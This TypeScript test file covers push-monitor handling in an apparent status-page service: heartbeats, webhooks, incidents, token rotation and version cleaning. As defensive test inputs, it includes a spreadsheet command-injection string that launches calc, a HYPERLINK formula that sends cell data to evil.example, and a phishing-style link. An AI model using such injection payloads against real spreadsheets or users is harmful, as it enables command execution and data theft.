import type { AdminMonitor, Incident, Overview, SoftwareDetail } from '@heartline/shared';
import { afterEach, describe, expect, it } from 'vitest';
import { parseConfig } from '../src/config/load.ts';
import { parsePush } from '../src/services/push.ts';
import { ADMIN, type Harness, harness } from './helpers.ts';

let h: Harness | null = null;
afterEach(async () => {
  await h?.close();
  h = null;
});

const yaml = (extra = '', site = '') => `
site: { title: Push, timezone: UTC ${site} }
groups:
  - name: Jobs
    monitors:
      - { id: backup, name: Nightly backup, type: push, interval: 1h, grace: 10m, autoIncident: true, token: "fixed-token-for-the-backup-job" }
      - { id: alerts, name: Alertmanager, type: push, heartbeat: false }
${extra}
auth:
  users:
    - { email: ${ADMIN.email}, name: Admin, password: ${ADMIN.password}, role: admin }
`;

const statusOf = async (id: string) => {
  const o: Overview = await (
    await h!.request('/api/v1/overview?days=1', { cookie: await h!.login() })
  ).json();
  return o.groups.flatMap((g) => g.services).find((s) => s.id === id)?.status;
};

describe('push payloads', () => {
  it('read heartbeats, Alertmanager and Grafana', () => {
    expect(parsePush({}, null)).toEqual({ status: 'up', latencyMs: null, message: null });
    expect(parsePush({ status: 'down', msg: 'disk full', latencyMs: '12.6' }, null)).toEqual({
      status: 'down',
      latencyMs: 13,
      message: 'disk full',
    });
    expect(parsePush({}, { status: 'firing', commonAnnotations: { summary: 'API 5xx' } })).toMatchObject({
      status: 'down',
      message: 'API 5xx',
    });
    expect(parsePush({}, { state: 'ok', title: 'All good' })).toMatchObject({
      status: 'up',
      message: 'All good',
    });
    expect(parsePush({ version: '1.4.2' }, { status: 'warning' })).toMatchObject({
      status: 'degraded',
      version: '1.4.2',
    });
    expect(() => parsePush({ status: 'sideways' }, null)).toThrow(/unknown status/);
  });
});

describe('push monitors', () => {
  it('turn a heartbeat into a check, and go down when it is overdue', async () => {
    h = await harness(yaml());
    const backup = h.runtime.monitors.require('backup');
    const push = (q = '') => h!.request(`/api/v1/push/fixed-token-for-the-backup-job${q}`);
    expect(await (await push()).json()).toEqual({ ok: true, status: 'up' });
    expect(await statusOf('backup')).toBe('operational');

    const t = Date.now();
    // On time: nothing recorded.
    let w = await h.runtime.push.watchdog(backup, t + 30 * 60_000);
    expect(w.record).toBe(false);
    // Overdue after interval + grace.
    w = await h.runtime.push.watchdog(backup, t + 71 * 60_000);
    expect(w).toMatchObject({ record: true, outcome: { status: 'down' } });
    await h.runtime.engine.record(backup, w.outcome, t + 71 * 60_000);
    expect(await statusOf('backup')).toBe('down');
    expect((await h.runtime.incidents.openAutomatic('backup'))?.title).toBe('Nightly backup is unavailable');

    // The next heartbeat recovers it.
    await push('?msg=done%20in%2042s&latencyMs=42000');
    expect(await statusOf('backup')).toBe('operational');
  });

  it('open one incident when two failures arrive at once', async () => {
    h = await harness(yaml());
    const push = (q = '') => h!.request(`/api/v1/push/fixed-token-for-the-backup-job${q}`);
    expect((await push()).status).toBe(200);
    // Two pushes in the same moment, e.g. two alerts of one group or two replicas behind a load balancer.
    await Promise.all([push('?status=down&msg=a'), push('?status=down&msg=b')]);
    expect(await statusOf('backup')).toBe('down');
    const incidents = await h.runtime.db.kysely.selectFrom('incidents').select('title').execute();
    expect(incidents).toEqual([{ title: 'Nightly backup is unavailable' }]);
  });

  it('keep the last status a webhook sent', async () => {
    h = await harness(yaml());
    const cookie = await h.login();
    const { url } = await (
      await h.request('/api/v1/admin/monitors/alerts/push-token', { method: 'POST', cookie })
    ).json();
    const path = new URL(url).pathname;
    const send = (body: unknown) => h!.request(path, { method: 'POST', json: body });
    expect((await send({ status: 'firing', commonAnnotations: { summary: 'High error rate' } })).status).toBe(
      200,
    );
    expect(await statusOf('alerts')).toBe('down');
    const w = await h.runtime.push.watchdog(h.runtime.monitors.require('alerts'), Date.now() + 86_400_000);
    // The scheduler never watches webhook monitors; their status stays until the next push.
    expect(w.outcome.status).toBe('down');
    await send({ status: 'resolved' });
    expect(await statusOf('alerts')).toBe('operational');
  });

  it('read JSON whatever the content type says, and refuse broken JSON objects', async () => {
    h = await harness(yaml());
    const path = '/api/v1/push/fixed-token-for-the-backup-job';
    const send = async (body: RequestInit['body'], type?: string) => {
      const res = await h!.request(path, {
        method: 'POST',
        body,
        headers: type ? { 'content-type': type } : {},
      });
      return [res.status, await res.json()];
    };
    const down = '{"status":"down","msg":"disk full"}';
    // What `curl -d` sends.
    expect(await send(down, 'application/x-www-form-urlencoded')).toEqual([
      200,
      { ok: true, status: 'down' },
    ]);
    expect(await send(down, 'text/plain')).toEqual([200, { ok: true, status: 'down' }]);
    expect(await send('status=up', 'application/x-www-form-urlencoded')).toEqual([
      200,
      { ok: true, status: 'up' },
    ]);
    const form = new FormData();
    form.set('status', 'down');
    expect(await send(form)).toEqual([200, { ok: true, status: 'down' }]);
    expect(await send('{"status":"up"}', 'application/json')).toEqual([200, { ok: true, status: 'up' }]);
    expect(await send('backup done', 'text/plain')).toEqual([200, { ok: true, status: 'up' }]);
    // Only a JSON object carries a status, so any other body is a plain heartbeat, as it always was.
    expect(await send('backup done', 'application/json')).toEqual([200, { ok: true, status: 'up' }]);

    for (const [body, type] of [
      ['{"status":"down"', 'application/json'],
      ['{"status":"down"', 'application/x-www-form-urlencoded'],
    ]) {
      const [status, res] = await send(body as string, type);
      expect([type, body, status, res.error]).toEqual([type, body, 400, 'the push body is not valid JSON']);
    }
    expect(await statusOf('backup')).toBe('operational');
  });

  it('keep what a push says out of the automatic incident', async () => {
    h = await harness(
      yaml(
        '      - { id: restore, name: Restore, type: push, autoIncident: true, dependsOn: [backup], token: "fixed-token-for-the-restore-job" }',
      ),
    );
    // A push message is the job's own text: internal addresses, or a link a monitored API answered with.
    const msg = 'pg_restore from 10.0.0.21:5432 failed, [sign in again](https://phish.example)';
    const push = (job: string) =>
      h!.request(`/api/v1/push/fixed-token-for-the-${job}-job?status=down&msg=${encodeURIComponent(msg)}`);
    await push('backup');
    await push('restore');
    const incidents: Incident[] = await (await h.request('/api/v1/incidents?active=true')).json();
    expect(incidents.map((i) => [i.title, i.updates.map((u) => u.message)]).toSorted()).toEqual([
      ['Nightly backup is unavailable', ['Automatic checks are failing.']],
      ['Restore is unavailable', ['Automatic checks are failing. Likely cause: Nightly backup is down.']],
    ]);
  });

  it('give new monitors a URL once, rotate it, and refuse unknown, fixed and paused ones', async () => {
    h = await harness(yaml());
    const cookie = await h.login();
    const created: AdminMonitor = await (
      await h.request('/api/v1/admin/monitors', {
        method: 'POST',
        cookie,
        json: { group: 'Jobs', spec: { id: 'sync', name: 'Sync', type: 'push', interval: '10m' } },
      })
    ).json();
    expect(created.pushUrl).toMatch(/\/api\/v1\/push\/hlp_/);
    expect(created.push?.prefix).toBe(
      new URL(created.pushUrl as string).pathname.split('/').at(-1)!.slice(0, 10),
    );
    const list: AdminMonitor[] = await (await h.request('/api/v1/admin/monitors', { cookie })).json();
    expect(list.find((m) => m.id === 'sync')).not.toHaveProperty('pushUrl');
    expect(JSON.stringify(list)).not.toContain('fixed-token-for-the-backup-job');

    const first = new URL(created.pushUrl as string).pathname;
    expect((await h.request(first)).status).toBe(200);
    const rotated = await (
      await h.request('/api/v1/admin/monitors/sync/push-token', { method: 'POST', cookie })
    ).json();
    expect((await h.request(first)).status).toBe(404);
    expect((await h.request(new URL(rotated.url).pathname)).status).toBe(200);
    expect(
      (await h.request('/api/v1/admin/monitors/backup/push-token', { method: 'POST', cookie })).status,
    ).toBe(409);
    expect((await h.request('/api/v1/push/hlp_nonsense')).status).toBe(404);

    await h.request('/api/v1/admin/monitors/sync/pause', { method: 'POST', cookie, json: { paused: true } });
    expect((await h.request(new URL(rotated.url).pathname)).status).toBe(202);
    expect((await h.request(`${new URL(rotated.url).pathname}?status=sideways`)).status).toBe(400);
  });

  it('stop accepting a fixed token once it is removed from status.yaml', async () => {
    h = await harness(yaml());
    const fixed = '/api/v1/push/fixed-token-for-the-backup-job';
    expect((await h.request(fixed)).status).toBe(200);
    // A generated URL of a monitor without a fixed token is kept.
    const cookie = await h.login();
    const { url } = await (
      await h.request('/api/v1/admin/monitors/alerts/push-token', { method: 'POST', cookie })
    ).json();
    const pushed = Date.now();
    await h.runtime.applyConfig(
      parseConfig(yaml().replace(', token: "fixed-token-for-the-backup-job"', ''), {}),
    );
    expect((await h.request(fixed)).status).toBe(404);
    expect((await h.request(new URL(url).pathname)).status).toBe(200);
    // The last heartbeat still counts, also for a monitor older than interval + grace.
    await h.runtime.db.kysely
      .updateTable('monitors')
      .set({ created_at: pushed - 86_400_000 })
      .where('id', '=', 'backup')
      .execute();
    const backup = h.runtime.monitors.require('backup');
    expect((await h.runtime.push.watchdog(backup, pushed + 30 * 60_000)).outcome.status).toBe('up');
    expect((await h.runtime.push.watchdog(backup, pushed + 71 * 60_000)).outcome.message).toMatch(
      /^no heartbeat for/,
    );
    const list: AdminMonitor[] = await (await h.request('/api/v1/admin/monitors', { cookie })).json();
    expect(list.find((m) => m.id === 'backup')?.push).toMatchObject({
      prefix: '',
      lastPushAt: expect.any(Number),
    });
    // The monitor gets a new URL from the UI like any other.
    const rotated = await (
      await h.request('/api/v1/admin/monitors/backup/push-token', { method: 'POST', cookie })
    ).json();
    expect((await h.request(new URL(rotated.url).pathname)).status).toBe(200);
  });

  it('accept pushes on a private site and limit them per address', async () => {
    h = await harness(yaml('rateLimit:\n  push: { max: 2, window: 1m }', ', public: false'));
    expect((await h.request('/api/v1/overview')).status).toBe(401);
    const path = '/api/v1/push/fixed-token-for-the-backup-job';
    expect((await h.request(path)).status).toBe(200);
    expect((await h.request(path)).status).toBe(200);
    expect((await h.request(path)).status).toBe(429);
  });

  it('clean the versions they report and ignore ones that name no release', async () => {
    h = await harness(yaml(), { env: { offline: true } });
    const cookie = await h.login();
    const created: AdminMonitor = await (
      await h.request('/api/v1/admin/monitors', {
        method: 'POST',
        cookie,
        json: {
          group: 'Jobs',
          spec: { id: 'deploy', name: 'Deploy', type: 'push', software: { product: 'my-app' } },
        },
      })
    ).json();
    const path = new URL(created.pushUrl as string).pathname;
    const software = async (): Promise<SoftwareDetail> =>
      (await h!.request('/api/v1/services/deploy/software', { cookie })).json();

    await h.request(`${path}?version=v1.24.3`);
    expect(await software()).toMatchObject({ version: '1.24.3', probeError: null });
    await h.request(`${path}?version=latest`);
    expect(await software()).toMatchObject({ version: '1.24.3', probeError: '"latest" is not a version' });
    await h.request(path, { method: 'POST', json: { version: "-2+3+cmd|' /C calc'!A0" } });
    expect(await software()).toMatchObject({ version: '1.24.3', probeError: '"-2" is not a version' });

    // A tool's whole `--version` line.
    await h.request(`${path}?version=${encodeURIComponent('my-app 1.24.3')}`);
    expect(await software()).toMatchObject({ version: '1.24.3', previousVersion: null, probeError: null });
    await h.request(path, { method: 'POST', json: { version: 'Docker version 27.0.3, build 7d4bcd8' } });
    expect(await software()).toMatchObject({ version: '27.0.3', previousVersion: '1.24.3' });

    // A build of your own may well be named by its commit.
    await h.request(`${path}?version=a1b2c3d`);
    expect(await software()).toMatchObject({
      version: 'a1b2c3d',
      previousVersion: '27.0.3',
      probeError: null,
    });

    // Cleaning leaves nothing a spreadsheet or a chat message would act on.
    const formula = '=HYPERLINK("http://evil.example/?x="&A1,"Update")';
    expect((await h.request(path, { method: 'POST', json: { version: formula } })).status).toBe(200);
    expect((await software()).version).toMatch(/^[0-9A-Za-z.-]+$/);
    const csv = await (await h.request('/api/v1/software/report.csv', { cookie })).text();
    expect(csv).toContain('deploy,my-app,');
    expect(csv).not.toContain('HYPERLINK(');
  });
});
